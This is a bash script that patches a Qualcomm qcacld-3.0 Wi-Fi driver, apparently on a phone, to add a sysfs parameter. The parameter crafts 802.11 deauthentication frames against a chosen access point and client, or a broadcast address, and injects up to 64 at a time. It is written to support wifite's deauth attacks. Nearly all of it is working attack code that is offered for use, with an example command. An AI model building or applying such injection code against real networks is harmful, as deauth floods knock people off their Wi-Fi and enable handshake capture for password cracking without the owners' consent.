#!/usr/bin/env bash
# apply-deauth-param.sh — add a parameterised deauth sysfs (inj_deauth) that
# crafts a targeted deauth and enqueues it DIRECTLY (the safe path, like
# inj_fire), so wifite's deauth can avoid the crashing netdev/aireplay path.
# Idempotent, anchored. Usage: ./apply-deauth-param.sh [QCACLD_DIR]
set -euo pipefail
Q="${1:-$HOME/qcacld3-cliffs-inject/wlan/qcacld-3.0}"
F="$Q/core/hdd/src/wlan_hdd_frame_inject.c"
[ -f "$F" ] || { echo "ERR: $F not found"; exit 1; }
echo ">> target: $F"

python3 - "$F" <<'PY'
import sys
p=sys.argv[1]
s=open(p,encoding='utf-8',errors='surrogateescape').read()
if 'inj_deauth_set' in s:
    print("-- inj_deauth already present"); sys.exit(0)

anchor='module_param_cb(inj_fire, &inj_fire_ops, NULL, 0644);\n'
if s.count(anchor)!=1:
    sys.exit("ERR: inj_fire module_param_cb anchor not unique")

block=r'''
/* ---- parameterised targeted deauth (direct-enqueue, safe path) -------------
 * Write "AP_MAC CLIENT_MAC [count]" (hex, colon-separated) to
 *   /sys/module/qca_cld3_qca6750/parameters/inj_deauth
 * e.g.  echo "d2:21:f9:98:6b:48 d0:21:f9:d8:6b:43 10" > .../inj_deauth
 * CLIENT_MAC may be ff:ff:ff:ff:ff:ff for a broadcast deauth. Frames are
 * crafted in-kernel and enqueued directly to the injection worker (NOT via the
 * netdev TX path aireplay uses), so it stays safe under concurrent capture. */
static int inj_deauth_set(const char *val, const struct kernel_param *kp)
{
	struct hdd_adapter *adapter = g_inj_test_adapter;
	struct inject_frame_req *req;
	unsigned int a[6], c[6];
	uint8_t deauth[26];
	int count = 1, n, i;

	if (!adapter || !adapter->injection_ctx)
		return -ENODEV;

	n = sscanf(val, "%x:%x:%x:%x:%x:%x %x:%x:%x:%x:%x:%x %d",
		   &a[0],&a[1],&a[2],&a[3],&a[4],&a[5],
		   &c[0],&c[1],&c[2],&c[3],&c[4],&c[5], &count);
	if (n < 12)
		return -EINVAL;
	if (count < 1) count = 1;
	if (count > 64) count = 64;

	/* fc=deauth(0xc0), addr1=DA(client), addr2=SA(AP), addr3=BSSID(AP) */
	deauth[0]=0xc0; deauth[1]=0x00; deauth[2]=0x00; deauth[3]=0x00;
	for (i=0;i<6;i++) deauth[4+i]  = (uint8_t)c[i];
	for (i=0;i<6;i++) deauth[10+i] = (uint8_t)a[i];
	for (i=0;i<6;i++) deauth[16+i] = (uint8_t)a[i];
	deauth[22]=0x00; deauth[23]=0x00; deauth[24]=0x07; deauth[25]=0x00; /* reason 7 */

	pr_err("INJDEAUTH: %d frames AP=%02x:%02x:%02x:%02x:%02x:%02x CL=%02x:%02x:%02x:%02x:%02x:%02x\n",
	       count, a[0],a[1],a[2],a[3],a[4],a[5], c[0],c[1],c[2],c[3],c[4],c[5]);

	for (i=0;i<count;i++) {
		req = qdf_mem_malloc(sizeof(*req));
		if (!req) break;
		req->frame_data = qdf_mem_malloc(sizeof(deauth));
		if (!req->frame_data) { qdf_mem_free(req); break; }
		qdf_mem_copy(req->frame_data, deauth, sizeof(deauth));
		req->frame_len = sizeof(deauth);
		req->tx_flags = 0; req->retry_count = 0; req->tx_rate = 0;
		req->timestamp = qdf_get_log_timestamp();
		req->session_id = (uint32_t)req->timestamp;
		req->submit_time = req->timestamp;
		req->queue_time = 0; req->process_time = 0; req->complete_time = 0;
		qdf_spin_lock_bh(&adapter->injection_ctx->queue_lock);
		qdf_list_insert_back(&adapter->injection_ctx->injection_queue, &req->node);
		qdf_spin_unlock_bh(&adapter->injection_ctx->queue_lock);
		qdf_sched_work(0, &adapter->injection_ctx->queue_work);
	}
	return 0;
}
static const struct kernel_param_ops inj_deauth_ops = { .set = inj_deauth_set };
module_param_cb(inj_deauth, &inj_deauth_ops, NULL, 0644);
'''
s=s.replace(anchor, anchor+block, 1)
open(p,'w',encoding='utf-8',errors='surrogateescape').write(s)
print(">> inj_deauth param inserted")
PY
echo ">> DONE. Rebuild qca_cld3_qca6750.ko."
